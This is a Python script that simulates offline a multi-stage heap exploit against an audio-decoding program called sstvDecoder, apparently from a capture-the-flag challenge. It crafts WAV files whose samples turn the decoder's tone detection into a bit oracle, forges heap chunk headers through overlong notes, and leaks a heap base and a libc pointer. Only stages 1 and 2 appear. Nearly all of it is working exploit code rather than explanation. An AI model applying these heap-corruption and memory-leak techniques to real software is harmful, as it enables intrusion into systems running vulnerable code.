#!/usr/bin/env python3
"""Full offline simulation of the sstvDecoder exploit (stages 1-3)."""
import struct, math, random, sys
sys.path.insert(0, '.')
from heapsim import HeapSim, p64, u64, req2size
from oracle_math import ab_linear, solve_tune

RATE = 500
W = int(0.03 * RATE)      # 15
B = int(0.01 * RATE)      # 5
POS0 = 2 * int(0.3 * RATE) + int(0.01 * RATE) + W   # 320
K = W - 1                 # 14

def leader_samples(A=8000):
    f = (1900.0 / RATE + 1.0 / (2 * B)) % 1.0
    return [int(round(A * math.cos(2 * math.pi * f * n))) for n in range(B)]

def make_header(data_off, rate=RATE):
    h = bytearray(b'\x00' * data_off)
    h[0:4] = b'RIFF'
    h[4:8] = struct.pack('<I', 0x41414141)
    h[8:12] = b'WAVE'
    h[0xc:0x10] = b'fmt '
    h[0x10:0x14] = struct.pack('<I', data_off - 0x1c)
    h[0x16:0x18] = struct.pack('<H', 1)      # channels
    h[0x18:0x1c] = struct.pack('<I', rate)
    h[0x22:0x24] = struct.pack('<H', 16)     # bits
    h[data_off - 8:data_off - 4] = b'data'
    h[data_off - 4:data_off] = struct.pack('<I', 0x1000)
    return h

def find_window_cfg(sim, fixed, free_pos, T, rng, tries=500):
    """Find values for window samples (excluding X at k=K) s.t. bit = [X > T]."""
    for attempt in range(tries):
        m = free_pos[attempt % len(free_pos)]
        vals = {p: rng.randint(-32768, 32767) for p in free_pos if p != m}
        f = dict(fixed); f.update(vals)
        a0, a1, b0, b1 = ab_linear(RATE, W, K, m, f)
        rngv = solve_tune(a0, a1, b0, b1, T)
        if rngv is None: continue
        lo, hi = rngv
        lo = max(lo, -32768); hi = min(hi, 32767)
        if lo > hi: continue
        # try a few candidate v values and verify numerically
        cands = [lo, (lo + hi) // 2, hi]
        for v in cands:
            vals[m] = v
            arr = [0] * W
            for p, val in fixed.items(): arr[p] = val
            for p, val in vals.items(): arr[p] = val
            def bit_for(X):
                arr[K] = X
                m1100 = sim.goertzel(arr, 0, W, RATE, 1100.0)
                m1300 = sim.goertzel(arr, 0, W, RATE, 1300.0)
                return 1 if m1100 > m1300 else 0
            bT = bit_for(T)
            bT1 = bit_for(T + 1)
            ok = (bT == 0 and bT1 == 1)
            if T - 1 >= -32768:
                ok = ok and bit_for(T - 1) == 0
            if T + 2 <= 32767:
                ok = ok and bit_for(T + 2) == 1
            if ok:
                return vals, arr
    return None

class Oracle:
    def __init__(self, sim, stage, rng):
        self.sim = sim; self.stage = stage; self.rng = rng
        self.cache = {}   # (j, T) -> (data_off, samples_dict, arr)
        self.trace = []   # (word, T, bit) for every query
    def build(self, j, T):
        """Return (data_off, window_dict) for stage 1/2 sample j threshold T."""
        if self.stage == 1:
            X_off = 0x5b0 + 2 * j
            size = 0x640
            size_sample = 0x31
            known = self.known
        else:
            X_off = 0x400 + 2 * j
            size = 0x640
            size_sample = 0x421
            known = self.known
        X_idx = POS0 + 7 * W - 1
        data_off = X_off - 2 * X_idx
        nsamples = (size - data_off) // 2
        assert data_off >= 0x24 and data_off % 2 == 0, hex(data_off)
        assert nsamples > POS0 + 7 * W, (nsamples, POS0 + 7 * W)
        # fixed/free positions in window
        fixed = {}
        off = 1
        for t in range(j - 1, -1, -1):
            sv = known[t]
            if sv >= 0x8000:
                sv -= 0x10000
            fixed[K - off] = sv; off += 1
        for _ in range(3):
            fixed[K - off] = 0; off += 1
        fixed[K - off] = size_sample; off += 1
        free_pos = list(range(0, K - off + 1))
        res = find_window_cfg(self.sim, fixed, free_pos, T, self.rng)
        assert res is not None, ('no cfg', self.stage, j, T)
        vals, arr = res
        return data_off, arr
    def query(self, j, T):
        data_off, arr = self.build(j, T)
        sim = self.sim
        if self.stage == 1:
            if sim.slots[2] is None:
                r = sim.upload(b'n', 0x20, b'\x00' * 0x20, b'x')
                assert r == 'uploaded into slot 2', r
            # build D1 (0x640 bytes at B1)
            buf = bytearray(make_header(data_off)) + bytearray(0x640 - data_off)
            samples = [0] * ((0x640 - data_off) // 2)
            ls = leader_samples()
            samples[0:B] = ls
            ws = POS0 + 6 * W
            arr[K] = 0
            for p in range(W):
                samples[ws + p] = arr[p]
            samples[ws + K] = 0  # X placeholder
            for i, s in enumerate(samples):
                struct.pack_into('<h', buf, data_off + 2 * i, s)
            sim.unload(1)
            r = sim.upload(b'n', 0x640, bytes(buf), b'x')
            assert r == 'uploaded into slot 1', r
            sim.unload(2)
            r = sim.convert(1)
        else:
            # build D0 (0x400 bytes at data0)
            buf = bytearray(make_header(data_off)) + bytearray(0x400 - data_off)
            # samples region within data0
            ns_in_buf = (0x400 - data_off) // 2
            samples = [0] * ns_in_buf
            ls = leader_samples()
            samples[0:B] = ls
            ws = POS0 + 6 * W
            arr[K] = 0
            for p in range(W):
                if ws + p < ns_in_buf:
                    samples[ws + p] = arr[p]
            # write samples
            for i, s in enumerate(samples):
                struct.pack_into('<h', buf, data_off + 2 * i, s)
            # chunk size field at D0[0x3f8:0x400]
            buf[0x3f8:0x400] = p64(0x421)
            sim.unload(0)
            r = sim.upload(b'n', 0x400, bytes(buf), b'x')
            assert r == 'uploaded into slot 0', r
            r = sim.convert(1)
        # parse vis
        if r == 'decoded': vis = 8
        elif r.startswith('vis='): vis = int(r[4:])
        else: raise RuntimeError('convert: %r' % r)
        if vis == -1: raise RuntimeError('vis=-1')
        bit = (vis >> 6) & 1
        self.trace.append((j, T, bit))
        return bit

def leak_sample(oracle, j, verbose=False):
    lo, hi = -32768, 32767
    n = 0
    while lo < hi:
        mid = (lo + hi) // 2
        bit = oracle.query(j, mid)
        if bit: lo = mid + 1
        else: hi = mid
        n += 1
    if verbose: print('  sample %d = %d (%#x) in %d queries' % (j, lo, lo & 0xffff, n))
    return lo & 0xffff

def run_1_2(verbose=True, base=0x555555554000, libc=0x7f1234500000, seed=12345):
    sim = HeapSim(base=base, libc=libc)
    rng = random.Random(seed)
    pr = print if verbose else (lambda *a, **k: None)
    # ---- initial layout ----
    r = sim.upload(b'n', 0x400, b'\x00' * 0x400, b'x'); pr('up0', r)
    r = sim.upload(b'n', 0x640, b'\x00' * 0x640, b'x'); pr('up1', r)
    r = sim.upload(b'n', 0x20, b'\x00' * 0x20, b'x'); pr('up2', r)
    # zero-init: unload1, upload1 with long notes zeroing slot2->data low byte
    sim.unload(1)
    notes = bytearray(b'A' * 0x698)
    notes[0x18:0x20] = p64(0)          # B1 prev_size
    notes[0x20:0x28] = p64(0x651)      # B1 size
    notes[0x668:0x670] = p64(0)        # struct2 prev_size
    notes[0x670:0x678] = p64(0x51)     # struct2 size
    r = sim.upload(b'n', 0x640, b'\x00' * 0x640, bytes(notes)); pr('zero-init up1', r)
    assert sim.slot_data(2) == base + 0x2a0 + 0xa60, hex(sim.slot_data(2))
    # ---- stage 1 ----
    orc = Oracle(sim, 1, rng); orc.known = []
    vals_s = []
    for j in range(3):
        v = leak_sample(orc, j, verbose=verbose)
        vals_s.append(v)
        orc.known = vals_s
    Kval = vals_s[0] | (vals_s[1] << 16) | (vals_s[2] << 32)
    pr('leaked K = %#x (expected %#x)' % (Kval, base >> 12))
    assert Kval == (base >> 12)
    H = (Kval << 12) + 0x2a0
    # ---- stage 2 setup ----
    r = sim.upload(b'n', 0x20, b'\x00' * 0x20, b'x'); pr('LC1 up2', r)
    sim.unload(1)
    notes = bytearray(b'A' * 0x6a0)
    notes[0x18:0x20] = p64(0)          # B1 prev_size
    notes[0x20:0x28] = p64(0x651)      # B1 size
    notes[0x3e0:0x3e8] = p64(0x21)     # nextchunk (H+0x868) size
    notes[0x400:0x408] = p64(0x21)     # chunk after nextchunk (H+0x888) size
    notes[0x420:0x428] = p64(0x421)    # (H+0x8a8, unused)
    notes[0x668:0x670] = p64(0)        # struct2 prev_size
    notes[0x670:0x678] = p64(0x51)     # struct2 size
    notes[0x698:0x6a0] = p64(H + 0x450)  # slot2->data = T
    r = sim.upload(b'n', 0x640, b'\x00' * 0x640, bytes(notes)); pr('LC3 up1', r)
    sim.unload(0)
    notes = bytearray(b'A' * 0x460)
    notes[0x20:0x28] = p64(0x411)      # data0 size
    notes[0x420:0x428] = p64(0x421)    # T size at H+0x448
    notes[0x458:0x460] = p64(H + 0x50) # struct1->data
    r = sim.upload(b'n', 0x400, b'\x00' * 0x400, bytes(notes)); pr('LC5 up0', r)
    sim.unload(2)
    fd = sim.rq(H + 0x450)
    pr('T fd = %#x expected %#x' % (fd, libc + 0x204b20))
    assert fd == libc + 0x204b20
    # ---- stage 2 leak ----
    orc2 = Oracle(sim, 2, rng); orc2.known = []
    vals_l = []
    for j in range(3):
        v = leak_sample(orc2, j, verbose=verbose)
        vals_l.append(v)
        orc2.known = vals_l
    P = vals_l[0] | (vals_l[1] << 16) | (vals_l[2] << 32)
    pr('leaked ptr = %#x (expected %#x)' % (P, libc + 0x204b20))
    assert P == libc + 0x204b20
    return sim, H, Kval, P, libc, rng

def main():
    sim, H, Kval, P, libc, rng = run_1_2(verbose=True)
    sim.dump_state('after stage2')

if __name__ == '__main__':
    main()
